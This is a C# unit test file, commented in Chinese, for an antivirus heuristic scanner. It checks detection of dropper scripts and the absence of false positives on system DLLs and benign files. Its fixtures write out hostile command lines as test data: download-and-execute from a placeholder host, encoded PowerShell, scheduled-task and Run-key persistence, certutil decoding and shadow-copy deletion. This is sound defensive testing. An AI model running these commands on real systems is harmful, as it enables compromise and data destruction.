using Xunit;
using AvFramework.Core.Heuristics;
using AvFramework.Core.Models;

namespace AvFramework.Core.Tests;

/// <summary>
/// 启发式评分引擎测试。
///
/// 重点有两类：
/// 1. **能报**：混淆脚本 / 双扩展名等结构必须能被抓出来；
/// 2. **不误报**：真实的 Windows 系统 DLL 与正常脚本必须低于阈值——
///    这是"启发式能不能默认开启"的前提，比"能报"更重要。
/// </summary>
public sealed class HeuristicScannerTests
{
    [Fact]
    public void Threshold_MovesWithSensitivity()
    {
        Assert.True(new HeuristicOptions { Sensitivity = HeuristicSensitivity.Lenient }.Threshold >
                    new HeuristicOptions { Sensitivity = HeuristicSensitivity.Balanced }.Threshold);
        Assert.True(new HeuristicOptions { Sensitivity = HeuristicSensitivity.Balanced }.Threshold >
                    new HeuristicOptions { Sensitivity = HeuristicSensitivity.Aggressive }.Threshold);
    }

    [Fact]
    public void ObfuscatedPowerShellScript_IsSuspicious_WithEvidence()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("dropper.ps1", string.Join("\n", new[]
        {
            "$x = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA'",
            "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAoAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQA='",
            "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')",
            "Start-Process powershell -WindowStyle Hidden",
            "schtasks /create /tn evil /tr evil.exe /sc onlogon",
            "Invoke-Expression ([System.Text.Encoding]::UTF8.GetString(([Convert]::FromBase64String($x))))"
        }));

        var verdict = HeuristicScanner.AnalyzeFile(script);

        Assert.Equal("Script", verdict.FileType);
        Assert.True(verdict.IsSuspicious, verdict.Summary);
        Assert.True(verdict.Score >= 55);
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_ENCODED_COMMAND");
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_DOWNLOAD");
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_PERSISTENCE");
        Assert.False(string.IsNullOrWhiteSpace(verdict.Sha256));
        Assert.Equal(64, verdict.Sha256.Length);
    }

    [Fact]
    public void BenignScript_IsNotSuspicious()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("hello.ps1",
            "Write-Host 'hello'\nGet-Date\n$items = Get-ChildItem $env:TEMP\nWrite-Output $items.Count\n");

        var verdict = HeuristicScanner.AnalyzeFile(script);

        Assert.Equal("Script", verdict.FileType);
        Assert.False(verdict.IsSuspicious, verdict.Summary);
        Assert.Equal(0, verdict.Score);
    }

    [Fact]
    public void ScriptKeywordsInsidePlainText_AreNotScored()
    {
        // 普通 txt 里出现 iex( / downloadstring 不代表恶意——脚本启发式只对脚本扩展名生效。
        using var workspace = new TempWorkspace();
        var file = workspace.WriteFile("notes.txt", "IEX (new-object net.webclient).downloadstring('x')\n");

        var verdict = HeuristicScanner.AnalyzeFile(file);

        Assert.Equal("Text", verdict.FileType);
        Assert.False(verdict.IsSuspicious);
        Assert.Equal(0, verdict.Score);
    }

    [Fact]
    public void DoubleExtension_IsFlaggedButNotEnoughOnItsOwn()
    {
        using var workspace = new TempWorkspace();
        var file = workspace.WriteFile("invoice.pdf.exe", "not really an executable");

        var verdict = HeuristicScanner.AnalyzeFile(file);

        Assert.Contains(verdict.Indicators, i => i.Id == "NAME_DOUBLE_EXTENSION");
        // 单一名称特征不足以判定为可疑：阈值 55，该权重只有 14。
        Assert.False(verdict.IsSuspicious);
    }

    [Fact]
    public void BidiOverrideInFileName_IsFlagged()
    {
        using var workspace = new TempWorkspace();
        var file = workspace.GetPath("photo\u202Etxt.exe");
        File.WriteAllText(file, "x");

        var verdict = HeuristicScanner.AnalyzeFile(file);

        Assert.Contains(verdict.Indicators, i => i.Id == "NAME_BIDI_OVERRIDE");
    }

    [Fact]
    public void HighEntropyRandomBinary_IsNotEnoughToBeSuspicious()
    {
        using var workspace = new TempWorkspace();
        var path = workspace.GetPath("blob.bin");
        var data = new byte[256 * 1024];
        new Random(42).NextBytes(data);
        File.WriteAllBytes(path, data);

        var verdict = HeuristicScanner.AnalyzeFile(path);

        // 随机数据既不是 PE 也不是脚本，没有任何恶意结构证据。
        Assert.False(verdict.IsSuspicious);
        Assert.Equal(0, verdict.Score);
    }

    [Fact]
    public void OwnTestAssembly_PassesWithoutAlert()
    {
        // 测试项目自身是一个真实的 .NET PE（含导入表、多个节区）——不应被判可疑。
        var path = typeof(HeuristicScannerTests).Assembly.Location;
        var verdict = HeuristicScanner.AnalyzeFile(path);

        Assert.Equal("PE", verdict.FileType);
        Assert.False(verdict.IsSuspicious, verdict.Summary);
    }

    [Fact]
    public void RealSystemBinaries_AreNotFlagged()
    {
        // 误报守门：对真实的、签名的 Windows 系统 DLL 做启发式分析，不允许越过默认阈值。
        var system32 = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.Windows), "System32");
        var candidates = new[]
        {
            "kernel32.dll", "user32.dll", "advapi32.dll", "shell32.dll",
            "gdi32.dll", "ntdll.dll", "ole32.dll", "comctl32.dll"
        };

        var analyzed = 0;
        foreach (var name in candidates)
        {
            var path = Path.Combine(system32, name);
            if (!File.Exists(path))
            {
                continue;
            }

            var verdict = HeuristicScanner.AnalyzeFile(path);
            analyzed++;
            Assert.False(verdict.IsSuspicious, name + " 被误判：" + verdict.Summary);
        }

        // 至少要有一个系统 DLL 被真正分析过，否则这个测试等于没跑。
        Assert.True(analyzed > 0, "系统中找不到可用于误报验证的系统 DLL");
    }

    [Fact]
    public void MinifiedJavaScriptBundle_IsNotScored()
    {
        // 回归测试：Trae CN 的 3.9MB Electron 主进程 main.js 曾因
        // "…iex("、"downloadstring" 这类字符串巧合被误判 61 分。
        // 决策：JS 不做字符级启发式评分（交给特征库），否则压缩包必然误报。
        using var workspace = new TempWorkspace();
        var bundle = string.Concat(
            "var a=function(){return navigator.iex(b)};",
            "var s=\"DownloadString\";var w=new XMLHttpRequest();",
            "var b64=\"", new string('A', 600), "\";",
            "var x=document.querySelector('.net.webclient');",
            new string('z', 40000));
        var file = workspace.WriteFile("main.js", bundle);

        var verdict = HeuristicScanner.AnalyzeFile(file);

        Assert.Equal("Script", verdict.FileType);
        Assert.Equal(0, verdict.Score);
        Assert.False(verdict.IsSuspicious, verdict.Summary);
        Assert.False(HeuristicScanner.IsScoredScript(file));
    }

    [Fact]
    public void VbsDropper_IsSuspicious()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("dropper.vbs", string.Join("\r\n", new[]
        {
            "Set shell = CreateObject(\"WScript.Shell\")",
            "Set http = CreateObject(\"MSXML2.XMLHTTP\")",
            "http.Open \"GET\", \"http://example.invalid/payload.exe\", False",
            "http.Send",
            "Set stream = CreateObject(\"ADODB.Stream\")",
            "shell.Run \"powershell -w hidden -enc SQBFAFgA\", 0, False",
            "shell.RegWrite \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x\", \"x.exe\""
        }));

        var verdict = HeuristicScanner.AnalyzeFile(script);

        Assert.True(verdict.IsSuspicious, verdict.Summary);
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_COM_SHELL");
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_DOWNLOAD");
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_BINARY_WRITER");
    }

    [Fact]
    public void BatchDropper_IsSuspicious()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("dropper.bat", string.Join("\r\n", new[]
        {
            "powershell -NoP -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "certutil -decode in.b64 out.exe",
            "schtasks /create /tn upd /tr out.exe /sc onlogon",
            "vssadmin delete shadows /all /quiet"
        }));

        var verdict = HeuristicScanner.AnalyzeFile(script);

        Assert.True(verdict.IsSuspicious, verdict.Summary);
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_CERTUTIL_LOLBIN");
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_SHADOW_COPY_DELETE");
        Assert.Contains(verdict.Indicators, i => i.Id == "SCRIPT_PERSISTENCE");
    }

    [Fact]
    public async Task Analyzer_ProducesAlertOnlyDetection_NeverAutoQuarantineByDefault()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("dropper.ps1",
            "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\n" +
            "powershell -w hidden -enc SQBFAFgA\n" +
            "schtasks /create /tn x /tr x.exe /sc onlogon\n" +
            "Start-Process calc -WindowStyle Hidden\n" +
            "[Convert]::FromBase64String('QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=')\n");

        var analyzer = new HeuristicAnalyzer(new HeuristicOptions());
        var detection = await analyzer.AnalyzeAsync(script);

        Assert.NotNull(detection);
        Assert.Equal("Heuristic", detection!.Engine);
        Assert.Equal("HEUR.RiskScore", detection.RuleId);
        Assert.True(detection.RiskScore >= 55);
        Assert.False(detection.AutoQuarantineAllowed);
        Assert.Contains("风险分", detection.Description);
    }

    [Fact]
    public async Task Analyzer_ReturnsNull_WhenDisabled()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("dropper.ps1",
            "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\n" +
            "powershell -w hidden -enc SQBFAFgA\n");

        var analyzer = new HeuristicAnalyzer(new HeuristicOptions { Enabled = false });
        Assert.Null(await analyzer.AnalyzeAsync(script));
    }

    [Fact]
    public async Task Analyzer_AllowsAutoQuarantine_OnlyWhenExplicitlyEnabled()
    {
        using var workspace = new TempWorkspace();
        var script = workspace.WriteFile("dropper.ps1",
            "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\n" +
            "powershell -w hidden -enc SQBFAFgA\n" +
            "schtasks /create /tn x /tr x.exe /sc onlogon\n");

        var analyzer = new HeuristicAnalyzer(new HeuristicOptions { AllowAutoQuarantine = true });
        var detection = await analyzer.AnalyzeAsync(script);

        Assert.NotNull(detection);
        Assert.True(detection!.AutoQuarantineAllowed);
    }

    [Fact]
    public void MissingFile_DoesNotThrow()
    {
        var verdict = HeuristicScanner.AnalyzeFile(
            Path.Combine(Path.GetTempPath(), "does-not-exist-" + Guid.NewGuid()));

        Assert.False(verdict.IsSuspicious);
        Assert.Equal("Unknown", verdict.FileType);
    }
}
